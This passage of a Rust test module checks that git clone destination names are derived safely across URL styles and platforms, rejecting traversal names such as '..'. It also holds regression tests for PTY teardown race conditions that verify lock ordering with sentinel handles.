        // The SAME validation applies to a url-DERIVED name: a url ending in `/..` derives dest `".."`,
        // which must be rejected too (not just the explicit-dir-name branch).
        assert!(git_clone(
            "https://example.com/owner/..".to_string(),
            parent.path(),
            None
        )
        .is_err());

        // clone_dest_name derives the repo name across url styles AND platform separators (a Windows
        // local-path clone source uses `\` — this was the windows-latest CI failure) and rejects any
        // name that could escape parent_dir. Pure + platform-independent, so it runs on every OS.
        assert_eq!(
            clone_dest_name("https://example.com/owner/repo.git", None).unwrap(),
            "repo"
        );
        assert_eq!(
            clone_dest_name("git@host:owner/repo.git", None).unwrap(),
            "repo"
        );
        assert_eq!(clone_dest_name("https://h/o/repo/", None).unwrap(), "repo"); // trailing slash trimmed
        assert_eq!(
            clone_dest_name("/tmp/koine_git_test_1", None).unwrap(),
            "koine_git_test_1"
        );
        assert_eq!(
            clone_dest_name(r"C:\Users\RUNNER~1\Temp\koine_git_test_2", None).unwrap(),
            "koine_git_test_2"
        );
        assert_eq!(
            clone_dest_name("ignored", Some("myclone")).unwrap(),
            "myclone"
        );
        assert!(clone_dest_name("https://h/o/..", None).is_err());
        assert!(clone_dest_name("x", Some("a/b")).is_err());
        assert!(clone_dest_name("x", Some(r"a\b")).is_err());
        assert!(clone_dest_name("x", Some("..")).is_err());
        assert!(clone_dest_name("x", Some("")).is_err());

        // A non-existent local url fails fast (git rejects the missing path — no network).
        assert!(git_clone("/no/such/path/repo.git".to_string(), parent.path(), None).is_err());
    }

    // --- PTY teardown / pty_start race (#810) --------------------------------
    //
    // On shell exit the coalescer takes the dead child and clears the session's `writer`/`master`;
    // `pty_start` installs a new session by taking the `child` lock FIRST and then storing fresh
    // `writer`/`master`. If teardown clears the handles without holding the `child` lock, a
    // `pty_start` that interleaves between the child-take and the clears installs handles that
    // teardown then wipes. `take_pty_child_and_clear_handles` must therefore hold the `child` lock
    // across the clears so the two are mutually exclusive; the tests drive that path via its
    // `_with_race_hook` variant, with sentinel handles so the lock-ordering is exercised without
    // opening a real PTY (the existing test convention). `teardown_holds_child_lock_while_clearing_handles`
    // is the deterministic regression guard (it probes the lock at the exact clear window);
    // `pty_start_racing_teardown_keeps_its_fresh_handles` documents the realistic end-to-end scenario.

    #[test]
    fn teardown_holds_child_lock_while_clearing_handles() {
        let child = Mutex::new(Some("child-N"));
        let writer = Mutex::new(Some("writer-N"));
        let master = Mutex::new(Some("master-N"));

        let mut child_lock_was_held = false;
        let reaped =
            take_pty_child_and_clear_handles_with_race_hook(&child, &writer, &master, || {
                // Teardown has taken the dead child and is about to clear writer/master — the exact
                // window a concurrent `pty_start` exploits. Probe the lock from another thread (so the
                // result is the genuine cross-thread state): teardown must still hold it here.
                std::thread::scope(|s| {
                    child_lock_was_held = s.spawn(|| child.try_lock().is_err()).join().unwrap();
                });
            });

        assert_eq!(
            reaped,
            Some("child-N"),
            "teardown should hand back the reaped child"
        );
        assert!(
            child_lock_was_held,
            "#810: teardown must hold the child lock while clearing writer/master, else a racing \
             pty_start interleaves and its fresh handles are clobbered"
        );
        assert!(
            writer.lock().unwrap().is_none(),
            "writer should be cleared by teardown"
        );
        assert!(
            master.lock().unwrap().is_none(),
            "master should be cleared by teardown"
        );
    }

    #[test]
    fn pty_start_racing_teardown_keeps_its_fresh_handles() {
        let child = Mutex::new(Some("child-N"));
        let writer = Mutex::new(Some("writer-N"));
        let master = Mutex::new(Some("master-N"));

        std::thread::scope(|s| {
            let mut start = None;
            take_pty_child_and_clear_handles_with_race_hook(&child, &writer, &master, || {
                // Mid-teardown (old child taken, handles about to clear), session N+1 starts.
                // `pty_start` takes the child lock first, so while teardown holds it this thread
                // parks until teardown completes, then installs its handles uncontended.
                start = Some(s.spawn(|| {
                    let mut cg = child.lock().unwrap_or_else(|e| e.into_inner());
                    *writer.lock().unwrap() = Some("writer-N+1");
                    *master.lock().unwrap() = Some("master-N+1");
                    *cg = Some("child-N+1");
                }));
                // Give the racing start a chance to contend for the child lock before we clear.
                std::thread::yield_now();
            });
            start
                .expect("start thread spawned")
                .join()
                .expect("start thread");
        });

        assert_eq!(
            *writer.lock().unwrap(),
            Some("writer-N+1"),
            "#810: the new session's writer was clobbered by the previous session's teardown"
        );
        assert_eq!(
            *master.lock().unwrap(),
            Some("master-N+1"),
            "#810: the new session's master was clobbered by the previous session's teardown"
        );
        assert_eq!(*child.lock().unwrap(), Some("child-N+1"));
    }

    // --- pty_stop / pty_start race (#829, #830) ------------------------------------
    //
    // Before this fix `pty_stop` cleared `writer`, took+reaped `child`, and cleared `master`
    // in three *separate* lock blocks — none of them serialized against `pty_start`.  A
    // `pty_start` racing in the gap installed a fresh `child`; the stop then `take()`d it,
    // `wait()`ed on a live shell (hang), and/or cleared the new session's `master` (#829).
    //
    // The fix routes `pty_stop` through `take_pty_child_and_clear_handles` so the only
    // `child.take()` lives inside the helper's held-`child`-lock critical section — the same
    // invariant #810 established for the coalescer-exit path.
    //
    // Testing strategy mirrors #810:
    //   • `pty_stop_teardown_with_race_hook` (non-Tauri, testable) mirrors `pty_stop`'s teardown
    //     body and accepts an `on_race_window` hook; post-fix it delegates to
    //     `take_pty_child_and_clear_handles_with_race_hook`.
    //   • `pty_stop_racing_start_does_not_take_new_child` drives it with a concurrent start
    //     installing session N+1 in the race window, asserting the new handles survive and stop
    //     reaps only the OLD child.

    /// Testable mirror of `pty_stop`'s teardown body (post-fix).
    ///
    /// Delegates to `take_pty_child_and_clear_handles_with_race_hook` so the `child` lock is
    /// held continuously while `writer`/`master` are cleared — the same serialized path used by
    /// the coalescer-exit teardown (#810).  Accepts an `on_race_window` hook (fired while the
    /// `child` lock is held) so the test can drive a concurrent `pty_start` at the exact point
    /// the old out-of-band code was vulnerable, and assert the new session's handles survive.
    #[cfg(test)]
    fn pty_stop_teardown_with_race_hook<C, W, M>(
        child: &Mutex<Option<C>>,
        writer: &Mutex<Option<W>>,
        master: &Mutex<Option<M>>,
        on_race_window: impl FnOnce(),
    ) -> Option<C> {
        // Delegate to the serialized helper: child lock held across both clears, racing start
        // must wait — its handles are never stolen or clobbered.
        take_pty_child_and_clear_handles_with_race_hook(child, writer, master, on_race_window)
    }

    /// Regression guard for #829/#830: a start racing `pty_stop` must never have its handles
    /// stolen or clobbered and `pty_stop` must reap only the OLD child.
    ///
    /// A concurrent `pty_start` installs session N+1 while the helper holds the child lock;
    /// it must park until teardown completes — the new session's child/writer/master are intact
    /// after the stop completes and stop reaps only the OLD child (session N).
    #[test]
    fn pty_stop_racing_start_does_not_take_new_child() {
        let child: Mutex<Option<&str>> = Mutex::new(Some("child-N"));
        let writer: Mutex<Option<&str>> = Mutex::new(Some("writer-N"));
        let master: Mutex<Option<&str>> = Mutex::new(Some("master-N"));

        let reaped = std::thread::scope(|s| {
            let mut start_handle = None;
            let reaped = pty_stop_teardown_with_race_hook(&child, &writer, &master, || {
                // Race window (fired while the child lock is held by the serialized helper):
                // a concurrent `pty_start` tries to install session N+1's handles but must
                // wait for the lock — its handles are never stolen or clobbered.
                start_handle = Some(s.spawn(|| {
                    let mut cg = child.lock().unwrap_or_else(|e| e.into_inner());
                    *writer.lock().unwrap_or_else(|e| e.into_inner()) = Some("writer-N+1");
                    *master.lock().unwrap_or_else(|e| e.into_inner()) = Some("master-N+1");
                    *cg = Some("child-N+1");
                }));
                // Give the racing start a chance to contend before we clear and release.
                std::thread::yield_now();
            });
            start_handle
                .expect("start thread spawned")
                .join()
                .expect("start thread panicked");
            reaped
        });

        assert_eq!(
            reaped,
            Some("child-N"),
            "#830: pty_stop must reap only the old session's child, not the new one"
        );
        assert_eq!(
            *child.lock().unwrap(),
            Some("child-N+1"),
            "#829/#830: pty_stop must not null the new session's child"
        );
        assert_eq!(
            *writer.lock().unwrap(),
            Some("writer-N+1"),
            "#829/#830: pty_stop must not clobber the new session's writer"
        );
        assert_eq!(
            *master.lock().unwrap(),
            Some("master-N+1"),
            "#829/#830: pty_stop must not clobber the new session's master"
        );
    }
}
